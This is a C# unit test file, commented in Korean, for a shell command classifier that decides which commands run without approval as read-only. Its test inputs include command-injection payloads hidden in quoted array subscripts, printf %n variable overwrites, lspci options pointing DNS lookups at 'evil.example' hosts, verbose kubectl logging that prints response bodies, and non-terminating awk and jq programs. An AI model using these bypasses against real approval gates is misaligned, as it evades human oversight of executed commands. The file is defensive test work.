// 루프 엔지니어링 20라운드 — 셸 내장 명령이 따옴표 안의 글자를 다시 해석하는 우회(test -v 첨자 · printf %n · ulimit 붙여 쓴 값),
// kubectl 로그 수준(-v=8 이상은 응답 본문 출력), lspci 의 DNS · 파일 옵션, 끝나지 않는 awk · jq
using Nubis;
using Xunit;

namespace Nubis.Tests;

public class ReadOnlyLoop20Tests
{
    private static bool Sh(string c) => ReadOnlyCommands.IsReadOnly(c, CommandShell.Sh);

    // bash 는 작은따옴표로 감싼 첨자도 산술식으로 풀며 그 안의 명령을 실행한다 (bash 5.2 로 확인)
    [Theory]
    [InlineData("test -v 'a[$(id)]'")]
    [InlineData("[ -v 'a[$(id)]' ]")]
    [InlineData("[ -v 'a[`id`]' ]")]
    [InlineData("/usr/bin/test -v 'a[$(id)]'")]
    [InlineData("df -h && [ -v 'PATH[$(id)]' ]")]
    [InlineData("[ x -a -v 'a[$(id)]' ]")]
    [InlineData("test -n x -o -v 'a[$(id)]'")]
    [InlineData("test '-v' 'a[$(id)]'")]
    [InlineData("test -v \"a[0]\"")]
    [InlineData("test -v HOME")]
    [InlineData("test -R 'a[$(id)]'")]
    [InlineData("[ 'a[$(id)]' -eq 0 ]")]   // ksh · zsh 는 피연산자를 산술식으로 푼다
    [InlineData("[ 1 -lt 'a[$(id)]' ]")]
    [InlineData("[ HOME -eq 0 ]")]
    [InlineData("[ -t 'a[$(id)]' ]")]
    [InlineData("[ -n 'a[$(id)]' ]")]
    [InlineData("[ x = 'a[$(id)]' ]")]
    [InlineData("[ -f '$(id)' ]")]
    [InlineData("[ '(' -v 'a[$(id)]' ')' ]")]
    [InlineData("[ '!' -v 'a[$(id)]' ]")]
    [InlineData("[ -f * ]")]   // 펼쳐진 파일 이름이 -v 와 첨자가 될 수 있다
    [InlineData("[ -o errexit ]")]
    [InlineData("[ -f /etc/hosts")]
    [InlineData("[ -f /etc/hosts -a ]")]
    [InlineData("[[ -v 'a[$(id)]' ]]")]
    [InlineData("[[ 'a[$(id)]' -eq 0 ]]")]
    [InlineData("[[ -f /etc/hosts ]]")]
    [InlineData("let 'a[$(id)]'")]
    [InlineData("declare 'a[$(id)]=1'")]
    [InlineData("typeset 'a[$(id)]=1'")]
    [InlineData("read -a 'a[$(id)]'")]
    [InlineData("unset 'a[$(id)]'")]
    [InlineData("((a[0]))")]
    public void 첨자를_평가하는_시험은_승인_창(string cmd) => Assert.False(Sh(cmd), cmd);

    [Theory]
    [InlineData("printf -v 'a[$(id)]' x")]
    [InlineData("printf '-v' PATH x")]
    [InlineData("printf '%n' PATH")]   // bash: PATH 가 출력한 글자 수로 바뀐다
    [InlineData("printf 'abc%n' PATH")]
    [InlineData("printf '%%%n' PATH")]
    [InlineData("printf '%-%sn' PATH")]
    [InlineData("printf '%d' 'a[$(id)]'")]
    [InlineData("printf '%d' 'PATH=1'")]
    [InlineData("printf '%*d' 'a[0]' 1")]
    [InlineData("printf '%s' '$(id)'")]
    [InlineData("ulimit -s1024")]
    [InlineData("ulimit -n5")]
    [InlineData("ulimit -c0")]
    [InlineData("ulimit -Sc0")]
    [InlineData("ulimit -cunlimited")]
    [InlineData("ulimit -nhard")]
    public void 변수나_한도를_바꾸는_내장_명령은_승인_창(string cmd) => Assert.False(Sh(cmd), cmd);

    [Theory]
    [InlineData("kubectl get pods -o name -v=8")]
    [InlineData("kubectl get pods -v=7")]
    [InlineData("kubectl get pods -v 9")]
    [InlineData("kubectl get pods -v9")]
    [InlineData("kubectl get pods -v=10")]
    [InlineData("kubectl get pods -v=06")]
    [InlineData("kubectl get pods -v=+9")]
    [InlineData("kubectl get pods -v")]
    [InlineData("kubectl get pods --v=9")]
    [InlineData("kubectl --v 9 get pods")]
    [InlineData("kubectl get pods -v=1 -v=9")]
    [InlineData("kubectl get pods -Av9")]
    [InlineData("kubectl get pods -Av=9")]
    [InlineData("kubectl get pods -A -v 9")]
    [InlineData("kubectl describe node n1 -v=10")]
    [InlineData("kubectl logs web -pv8")]
    [InlineData("kubectl get pods --vmodule=round_trippers=9")]
    [InlineData("kubectl get pods --vmodule round_trippers=9")]
    public void 응답_본문을_찍는_kubectl_로그_수준은_승인_창(string cmd) => Assert.False(Sh(cmd), cmd);

    [Theory]
    [InlineData("lspci -q")]
    [InlineData("lspci -Q")]
    [InlineData("lspci -vq")]
    [InlineData("lspci -q -i /dev/null -O net.domain=abc.evil.example")]
    [InlineData("lspci -O net.cache_name=/tmp/x")]
    [InlineData("lspci -Onet.domain=x.evil.example")]
    [InlineData("lspci -s 00:1f.0 -O net.domain=x")]
    [InlineData("lspci -p /tmp/map")]
    [InlineData("lspci -F /tmp/dump")]
    [InlineData("lspci -H1")]
    [InlineData("lspci -xxx")]
    [InlineData("lspci -s")]
    public void lspci_의_조회_밖_옵션은_승인_창(string cmd) => Assert.False(Sh(cmd), cmd);

    [Theory]
    [InlineData("awk 'BEGIN{while(1);}'")]
    [InlineData("awk 'BEGIN{for(;;);}'")]
    [InlineData("awk 'BEGIN{for (i=0; ; i++);}'")]
    [InlineData("awk 'BEGIN{do {} while (1)}'")]
    [InlineData("awk 'function f(){f()} BEGIN{f()}'")]
    [InlineData("jq -n 'def f: f; f'")]
    [InlineData("jq -n 'repeat(1)'")]
    [InlineData("jq -n '1|recurse(.+1)'")]
    [InlineData("jq -n 'range(infinite)'")]
    public void 끝나지_않는_awk_jq_는_승인_창(string cmd) => Assert.False(Sh(cmd), cmd);

    [Theory]
    [InlineData("[ -f /etc/os-release ]")]
    [InlineData("[ -d /var/log/nginx ] && ls /var/log/nginx")]
    [InlineData("test -e /var/run/reboot-required && echo yes")]
    [InlineData("[ -d \"$HOME/app\" ] && echo yes")]
    [InlineData("[ \"$USER\" = root ] && echo root")]
    [InlineData("[ -f /etc/hosts -a -r /etc/hosts ]")]
    [InlineData("[ 1 -eq 1 ]")]
    [InlineData("[ /etc/hosts -nt /etc/hostname ]")]
    [InlineData("[ -z x ]")]
    [InlineData("test x")]
    [InlineData("printf '%s\\n' hello")]
    [InlineData("printf 'CPU: %d%%\\n' 42")]
    [InlineData("printf '%-10s %5.1f\\n' 3 1.5")]
    [InlineData("printf '=== disk ===\\n'; df -h")]
    [InlineData("ulimit")]
    [InlineData("ulimit -a")]
    [InlineData("ulimit -n")]
    [InlineData("ulimit -Hn")]
    [InlineData("ulimit -aH")]
    [InlineData("lspci")]
    [InlineData("lspci -nnk")]
    [InlineData("lspci -vvv -s 00:1f.0")]
    [InlineData("lspci -d 10de:")]
    [InlineData("lspci | grep -i vga")]
    [InlineData("kubectl get pods -v=6")]
    [InlineData("kubectl get pods -v 0")]
    [InlineData("kubectl --v=4 get pods -A")]
    [InlineData("kubectl get pods -lapp=v8")]
    [InlineData("kubectl get pods -nv8")]
    [InlineData("awk '{for (i = 1; i <= NF; i++) s += $i} END {print s}' /var/log/syslog")]
    [InlineData("jq '.while' /var/log/app.log")]
    public void 일상_조회는_그대로_자동(string cmd) => Assert.True(Sh(cmd), cmd);

    [Fact]
    public void run_kubectl_도_같은_로그_수준_규칙()
    {
        Assert.True(KubectlArgs.IsReadOnly(new[] { "get", "pods", "-v=6" }));
        Assert.False(KubectlArgs.IsReadOnly(new[] { "get", "pods", "-o", "name", "-v=8" }));
        Assert.Null(KubectlArgs.Validate(new[] { "get", "pods", "-v=8" }));   // 승인받은 실행은 그대로 된다
    }
}
